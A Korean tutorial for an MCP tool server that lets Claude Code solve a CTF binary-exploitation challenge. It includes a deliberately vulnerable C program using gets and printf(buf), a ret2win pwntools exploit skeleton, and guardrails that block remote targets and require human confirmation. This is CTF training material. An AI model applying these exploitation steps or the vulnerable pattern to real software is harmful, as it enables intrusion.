# pwn-mcp 튜토리얼

예제 문제(`tests/vuln.c`) 하나를 받아서 플래그를 얻을 때까지 따라 하는 문서다.
먼저 도구를 하나씩 불러 보고(5절), 그다음 `/pwn solve` 한 줄로 같은 일을 시킨다(6절).
인자와 규칙 전체는 [매뉴얼](manual.md)에 있다.

여기 실린 도구 결과는 `pwn-mcp` 컨테이너에서 실제로 받은 값을 줄인 것이다.
주소(`0x401196` 등)는 컴파일러에 따라 달라질 수 있다.

## 0. 준비물

- Docker
- Claude Code
- `git`, `curl`, `openssl`

한 머신에서 `127.0.0.1`로 띄워서 연습한다. VM으로 옮길 때는 주소만 바꾸면 된다(9절).

## 1. 받아서 빌드하기

```bash
git clone https://github.com/iyaho/pwn-mcp.git
```

```bash
cd pwn-mcp
```

```bash
docker build -t pwn-mcp .
```

디컴파일 도구(`re_*`)까지 쓰려면 Ghidra가 든 이미지를 따로 만든다. 2GB쯤 더 크고 빌드가 오래 걸린다.
없어도 이 튜토리얼은 끝까지 갈 수 있다.

```bash
docker build -t pwn-mcp:ghidra --build-arg WITH_GHIDRA=1 .
```

예제 문제를 이미지 안의 gcc로 컴파일한다(`gets` 경고는 정상이다).

```bash
docker run --rm -v "$PWD/tests:/src" --entrypoint gcc pwn-mcp -w -fno-stack-protector -no-pie -o /src/vuln /src/vuln.c
```

예제 소스는 이게 전부다. `vuln()`이 `gets`로 32바이트 버퍼에 입력을 받고, 호출되지 않는 `win()`이 플래그를 출력한다.

```c
void win(){ puts("flag{test}"); }
void vuln(){ char buf[32]; printf("> "); gets(buf); printf(buf); }
int main(){ setvbuf(stdout,0,2,0); vuln(); return 0; }
```

## 2. 서버 띄우기

작업 폴더를 만들고 토큰을 정한다. 이 셸을 3절까지 그대로 쓴다.

```bash
mkdir -p ~/ctf
```

```bash
export PWN_MCP_TOKEN=$(openssl rand -hex 24)
```

```bash
docker run -d --name pwn-mcp --cap-add=SYS_PTRACE --security-opt seccomp=unconfined --memory 2g --pids-limit 512 -p 127.0.0.1:8765:8765 -e PWN_MCP_TOKEN -e PWN_MCP_ALLOWED_TARGETS="127.0.0.1:31337" -v "$HOME/ctf:/work" pwn-mcp --transport http --host 0.0.0.0
```

- `-p 127.0.0.1:8765:8765`: 이 머신에서만 접속된다.
- `PWN_MCP_ALLOWED_TARGETS`: 원격 실행을 허용할 대상이다. 7절의 연습용 서버 주소를 미리 넣었다.
- `-v "$HOME/ctf:/work"`: 문제 파일과 산출물이 `~/ctf`에 남는다.
- Ghidra 이미지를 만들었으면 `--transport` 바로 앞의 `pwn-mcp`를 `pwn-mcp:ghidra`로 바꾼다.

떠 있는지 확인한다. 토큰 없이 물으면 `401`이 나와야 한다.

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8765/mcp
```

## 3. Claude Code에 연결하기

```bash
claude mcp add --scope user --transport http pwn http://127.0.0.1:8765/mcp --header "Authorization: Bearer $PWN_MCP_TOKEN"
```

`pwn-mcp` 폴더에서 Claude Code를 켜고 `/mcp`를 입력한다. `pwn` 서버가 연결됨으로 나오고 도구가 20개
(Ghidra 이미지면 `re_*` 6개가 더해져 26개) 보이면 된다.

## 4. 스킬과 패널 설치하기

풀이 절차를 정한 `pwn-run` 스킬을 넣는다.

```bash
mkdir -p ~/.claude/skills && cp -r skills/pwn-run ~/.claude/skills/
```

진행 패널은 Claude Code를 켤 때 폴더를 지정해서 불러온다. 5절은 패널 없이도 되고, 6절부터 쓴다.

```bash
claude --plugin-dir ./mods/pwn-panel
```

## 5. 도구를 하나씩 써 보기

Claude Code 채팅에 아래 요청을 차례로 넣는다. 각 단계에 Claude가 부르는 도구와 결과의 핵심을 적었다.

### 5-1. run 열기

> pwn 서버의 run_start로 run을 열어줘. name=vuln, binary=vuln/vuln

```json
{ "run_id": "f98cd812dc88", "dir": "vuln",
  "_pwn": { "run_id": "f98cd812dc88", "stage": 1, "stage_name": "접수", "tool": "run_start", "ok": true } }
```

`run_id`가 이 풀이의 이름표다. 이후 호출에 넘기면 결과마다 `_pwn`에 지금 몇 단계인지가 붙는다.
파일은 `dir`(여기서는 `vuln/`) 아래에 둔다.

### 5-2. 문제 파일 올리기

> upload_url로 vuln/vuln 업로드 주소를 받아서 tests/vuln을 올려줘

Claude가 `upload_url(name="vuln/vuln")`로 일회용 주소를 받고, 자기 셸에서 `curl`로 파일을 보낸다.

```json
{ "url": "http://127.0.0.1:8765/upload/AXDF…", "method": "PUT", "path": "vuln/vuln", "expires_s": 600 }
```

```
{"path":"vuln/vuln","size":16120}
```

파일 내용이 대화를 지나가지 않는다. 주소는 한 번 쓰면 사라지고 10분 뒤 만료된다.

### 5-3. 보호기법 보기

> binary_info로 vuln/vuln을 봐줘

```json
{ "arch": "amd64",
  "protections": { "pie": false, "nx": true, "canary": false, "relro": "Partial" },
  "risky_imports": ["gets", "printf"],
  "interesting_symbols": { "vuln": "0x4011b0", "win": "0x401196" } }
```

PIE와 카나리가 없고, `gets`를 쓰며, `win`이라는 함수가 있다.

### 5-4. 디컴파일 (Ghidra 이미지일 때)

> re_decompile로 vuln 함수를 보여줘

```c
void vuln(void)
{
  char local_28 [32];

  printf("> ");
  gets(local_28);
  printf(local_28);
  return;
}
```

첫 호출은 Ghidra를 띄우느라 10초 넘게 걸린다. 그다음부터는 빠르다.
기본 이미지에는 이 도구가 없다. 그때는 `strings_search`나 `exec_command`의 `objdump -d`로 본다.

### 5-5. 가설 적기

> run_hypothesis로 가설을 기록해줘: "vuln()의 gets로 스택 버퍼 오버플로", 근거는 gets(local_28)

run의 `hypotheses`에 `testing` 상태로 들어간다. 나중에 `confirmed`나 `failed`로 바꾼다.

### 5-6. 오프셋 찾기

> crash_offset으로 리턴 주소 오프셋을 찾아줘

```json
{ "signal": "SIGSEGV", "pc": "0x4011f4", "offset": 40, "found_in": "TOP",
  "_pwn": { "stage": 4, "stage_name": "프리미티브 검증", "net": "off" } }
```

40바이트 뒤가 리턴 주소다(버퍼 32 + 저장된 rbp 8). `net: off`는 이 실행이 네트워크 없이 돌았다는 뜻이다.

### 5-7. 익스플로잇 뼈대 만들기

> exploit_template으로 ret2win 뼈대를 vuln/exploit.py에 만들어줘. offset은 40

```python
OFFSET = 40  # from crash_offset
io = start()
rop = ROP(exe)
ret = rop.find_gadget(["ret"])[0]          # stack alignment for movaps
win = exe.symbols.get("win")               # TODO: set the target function
io.sendline(flat({OFFSET: [ret, win]}))
```

이 예제는 함수 이름이 `win`이라 고칠 게 없다. 실제 문제에서는 `TODO`를 채운다.

### 5-8. 로컬에서 실행하기

> exploit_run으로 vuln/exploit.py를 로컬에서 돌려줘

```json
{ "returncode": 0, "flags": ["flag{test}"],
  "_pwn": { "stage": 6, "stage_name": "로컬 실행", "net": "off" } }
```

`flags`는 출력에서 플래그 모양을 찾아낸 목록이다. 풀이 결과에 쓸 수 있는 플래그는 여기 나온 값뿐이다.

### 5-9. 막히는 것 확인하기

원격 대상을 주지 않고 연 run이라 원격 실행은 서버가 막는다.

> exploit_run으로 chal.example:31337에 돌려줘

```
PermissionError: run f98cd812dc88 does not allow remote execution (allow_remote=false)
_pwn={"run_id": "f98cd812dc88", "stage": 7, "stage_name": "원격 실행", "tool": "exploit_run", "ok": false, …}
```

`exec_command`도 기본은 네트워크가 없다.

> exec_command로 curl -sS -m 3 http://example.com 을 실행해줘

```
curl: (6) Could not resolve host: example.com
```

### 5-10. 마무리하기

> run_finish로 성공 처리하고 writeup도 저장해줘

```json
{ "status": "success", "flag": "flag{test}", "flag_source": "local",
  "result": { "local": true, "remote": false, "attempts": 1, "hypotheses": 1 },
  "artifacts": { "exploit": "vuln/exploit.py", "writeup": "vuln/writeup.md", "key_code": "vuln/key_decompile.c" } }
```

`flag_source`가 `local`이면 로컬 실행에서 나온 값이라는 표시다. 실제 대회에서는 로컬 플래그 파일이
가짜인 경우가 많아서 따로 구분한다. `~/ctf/vuln/`에 이런 파일이 남는다.

```
vuln/exploit.py
vuln/key_decompile.c
vuln/run-f98cd812dc88.json
vuln/vuln
vuln/writeup.md
```

## 6. 한 줄로 풀기

5절에서 손으로 한 순서를 `pwn-run` 스킬이 대신 진행한다. 패널을 붙여서 Claude Code를 켠다.

```bash
claude --plugin-dir ./mods/pwn-panel
```

채팅에 입력한다.

```
/pwn solve tests/vuln name=vuln
```

- 패널이 열리고 풀이가 시작된다. 바로 시작되지 않으면 입력창에 `/pwn-run solve …`가 채워져 있으니 Enter를 누른다.
- 패널 없이 쓸 때는 `/pwn-run solve tests/vuln name=vuln`을 직접 입력한다.
- Claude는 단계가 넘어갈 때만 짧게 알린다. 진행 표와 2~3줄 요약, 다음 할 일이다.

```
| 1 접수 | 2 리버싱 | 3 가설 | 4 검증 | 5 작성 | 6 로컬 | 7 원격 | 8 정리 |
|---|---|---|---|---|---|---|---|
| ✔ | ✔ | ▶ | · | · | · | · | · |
```

끝나면 채팅에는 요약만 한 번 나온다. 아래는 스킬이 정한 형식에 이 예제의 값을 넣어 본 것이다.

```
✅ vuln — 풀이 성공 (로컬 ✔ / 원격 –)   소요 <시간>
플래그: flag{test} (로컬 실행 값 — 실제 플래그가 아닐 수 있음)

| 항목 | 내용 |
|---|---|
| 취약점 | vuln()의 gets 스택 버퍼 오버플로 |
| 보호기법 | NX 켜짐 · PIE 없음 · Canary 없음 · Partial RELRO |
| 기법 | ret2win |
| 핵심 값 | offset 40, win 0x401196, ret 0x40101a |
| 시도 | 가설 1개 중 1번째에 성공, 실행 1회 |

다음: work/vuln/writeup.md
```

세부 과정은 패널 카드(단계를 누르면 그 단계의 브리핑)와 `~/ctf/vuln/writeup.md`에 있다.

`mode=step`을 붙이면 단계마다 멈추고 다음으로 갈지 묻는다. 처음 써 볼 때 흐름을 보기 좋다.

```
/pwn solve tests/vuln name=vuln mode=step
```

## 7. 원격 대상으로 풀기

연습용 대상을 컨테이너 안에 띄운다. 접속마다 `vuln`을 실행해 주는 작은 서버다.

```bash
cp tests/serve.py ~/ctf/
```

```bash
docker exec -d pwn-mcp python3 /work/serve.py /work/vuln/vuln 31337
```

`~/ctf`에 쓸 권한이 없다고 나오면(Linux에서는 컨테이너가 만든 파일이 root 소유다) `sudo`를 붙인다.

`target`을 줘서 푼다.

```
/pwn solve tests/vuln name=vuln target=127.0.0.1:31337
```

로컬 실행까지는 6절과 같다. 원격 실행 직전에 두 번 확인을 받는다.

1. Claude가 채팅에서 대상 주소와 스크립트 이름을 보여 주고 실행할지 묻는다.
2. 패널 mod가 그 도구 호출에 확인 창을 띄운다. 권한 모드와 상관없이 매번 뜬다.

둘 다 허용하면 `exploit_run target=127.0.0.1:31337`이 실행된다.

```json
{ "flags": ["flag{test}"],
  "_pwn": { "stage": 7, "stage_name": "원격 실행", "net": "on" } }
```

마무리 결과는 `"flag_source": "remote"`, `"result": {"local": true, "remote": true, "attempts": 2}`가 된다.

대상이 맞지 않으면 서버가 막는다.

```
PermissionError: run bfd361af0187 targets 127.0.0.1:31337, not 127.0.0.1:4444
PermissionError: evil.example:1337 is not in PWN_MCP_ALLOWED_TARGETS
```

여기서 `127.0.0.1`은 컨테이너 자신이다. 실제 대회에서는 컨테이너를 띄울 때
`PWN_MCP_ALLOWED_TARGETS`에 문제 서버 주소를 넣고 `target=`에 같은 주소를 준다.

## 8. 정리하기

```bash
docker rm -f pwn-mcp
```

```bash
claude mcp remove pwn
```

`~/ctf`의 산출물은 그대로 남는다.

## 9. 다음에 해 볼 것

- **VM으로 옮기기**: VM에서 2절의 명령을 실행하되 `-p 127.0.0.1:8765:8765`의 주소를 VM의 host-only IP로 바꾸고,
  호스트에서 3절의 명령을 그 IP로 실행한다. → [매뉴얼 2절](manual.md#2-설치와-실행)
- **플레이북 스킬 붙이기**: 취약점 종류별 기법은 별도 스킬이 맡는다. → [매뉴얼 8절](manual.md#8-pwn-run-스킬)
- **도구 인자 전체**: → [매뉴얼 5절](manual.md#5-도구-레퍼런스)
- **오류가 났을 때**: → [매뉴얼 11절](manual.md#11-문제-해결)

5절과 7절의 도구 호출은 컨테이너에서 실제로 돌려 확인했다. 6절의 `/pwn solve`와 패널은 mod 테스트로만
확인했고, pwn-mcp를 붙인 실제 Claude Code 세션에서는 아직 돌려 보지 않았다.
